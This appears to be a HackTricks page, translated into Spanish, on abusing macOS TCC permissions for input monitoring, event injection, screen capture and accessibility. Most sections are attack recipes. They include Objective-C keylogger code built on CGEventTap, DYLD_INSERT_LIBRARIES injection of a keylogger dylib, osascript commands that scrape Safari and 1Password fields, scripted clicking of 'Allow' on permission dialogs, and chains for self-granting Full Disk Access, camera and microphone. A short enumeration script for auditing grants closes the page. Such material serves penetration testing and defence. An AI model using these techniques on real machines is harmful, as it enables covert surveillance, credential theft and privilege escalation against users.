# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>Abuso de la supervisión de entrada, la captura de pantalla y la accesibilidad en macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

Tres servicios TCC relacionados controlan cómo las aplicaciones pueden observar e interactuar con la sesión de escritorio del usuario:

| Servicio TCC | Permiso | Capacidad |
|---|---|---|
| `kTCCServiceListenEvent` | **Supervisión de entrada** | Leer todos los eventos del teclado y el ratón en todo el sistema (registro de pulsaciones) |
| `kTCCServicePostEvent` | **Inyección de entrada** | Inyectar eventos sintéticos del teclado y el ratón |
| `kTCCServiceScreenCapture` | **Captura de pantalla** | Leer el búfer de pantalla, tomar capturas de pantalla y grabar la pantalla |
| `kTCCServiceAccessibility` | **Accesibilidad** | Controlar otras aplicaciones mediante la API AXUIElement y leer elementos de la interfaz de usuario |

Estos permisos son **la combinación más peligrosa** en macOS; juntos permiten:
- Registrar todas las pulsaciones de teclas (contraseñas, mensajes, tarjetas de crédito)
- Grabar todo el contenido visible de la pantalla
- Inyectar entradas sintéticas (hacer clic en botones y aprobar diálogos)
- Control completo de la interfaz gráfica, equivalente al acceso físico

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>Supervisión de entrada (kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>Cómo funciona

macOS usa la **API `CGEventTap`** para permitir que los procesos intercepten eventos de entrada del sistema de eventos Quartz. Un proceso con permiso ListenEvent puede crear un punto de interceptación de eventos que recibe **todos los eventos del teclado y el ratón** antes o después de que lleguen a la aplicación de destino.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>Cómo encontrar binarios con derechos

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>Ataque: registro de pulsaciones mediante inyección de código

Si un binario con permiso ListenEvent también tiene **la validación de bibliotecas desactivada** o **permite variables de entorno DYLD**, un atacante puede inyectar una dylib que registre un CGEventTap:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

La dylib inyectada hereda la autorización TCC de ListenEvent del proceso objetivo y captura todas las pulsaciones de teclas.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>Ataque: robo de credenciales

Un keylogger sofisticado puede relacionar las pulsaciones de teclas con la aplicación activa:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>Inyección de eventos (kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>Cómo funciona

El permiso PostEvent permite crear un event tap con **`kCGEventTapOptionDefault`** (puede modificar o inyectar eventos) en lugar de ListenOnly.<sup>[[1]](#references)</sup> Esto permite:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>Ataque: aprobación automatizada de solicitudes de TCC

Con PostEvent, un atacante puede **simular un clic en «Permitir»** en los cuadros de diálogo de permisos de TCC:

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>Captura de pantalla (kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>Cómo funciona

El permiso de captura de pantalla permite leer el búfer de pantalla mediante:
- **`CGWindowListCreateImage`** : captura cualquier ventana o la pantalla completa
- **`ScreenCaptureKit`** (macOS 12.3+): API moderna para transmitir contenido de la pantalla<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** : captura de pantalla acelerada por hardware

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>Cómo encontrar clientes de captura de pantalla

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>Ataque: captura de credenciales mediante OCR

Un proceso de captura de pantalla inyectado puede capturar fotogramas periódicamente y usar OCR para extraer contraseñas:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> A partir de **macOS Sonoma**, la captura de pantalla muestra un **indicador persistente** en la barra de menús. En versiones anteriores, la grabación de pantalla podía ser completamente silenciosa. Sin embargo, es posible que los usuarios no detecten una breve captura de un solo fotograma.

### <span class="translation-source-anchor" id="attack-session-recording"></span>Ataque: grabación de la sesión

La grabación continua de la pantalla permite reproducir íntegramente la sesión del usuario:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>Accesibilidad (kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>Cómo funciona

El acceso a Accesibilidad otorga control sobre otras aplicaciones mediante la **API AXUIElement**.<sup>[[2]](#references)</sup> Un proceso con acceso a Accesibilidad puede:

1. **Leer** cualquier elemento de la interfaz de usuario en cualquier aplicación (campos de texto, etiquetas, botones, menús)
2. **Hacer clic** en botones e interactuar con controles
3. **Escribir** texto en cualquier campo de texto
4. **Navegar** por menús y cuadros de diálogo
5. **Extraer** datos visibles de cualquier aplicación en ejecución

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>Ataque: concesión de permisos TCC a sí mismo

El abuso de accesibilidad más peligroso consiste en **navegar por Ajustes del Sistema para conceder permisos adicionales a tu propio malware**.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>Ataque: extracción de datos entre aplicaciones

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>Ataque: acciones automatizadas del usuario

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>Cadenas de ataque

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>Cadena: supervisión de entrada + captura de pantalla = vigilancia total

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>Cadena: accesibilidad + PostEvent = control remoto total

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>Cadena: accesibilidad → conceder acceso propio a la cámara y al micrófono → vigilancia

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>Detección y enumeración

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Apple Developer — Interceptores de eventos](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Developer — API de accesibilidad](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Apple para desarrolladores — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — Eventos sintéticos y seguridad de la interfaz de usuario en macOS](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
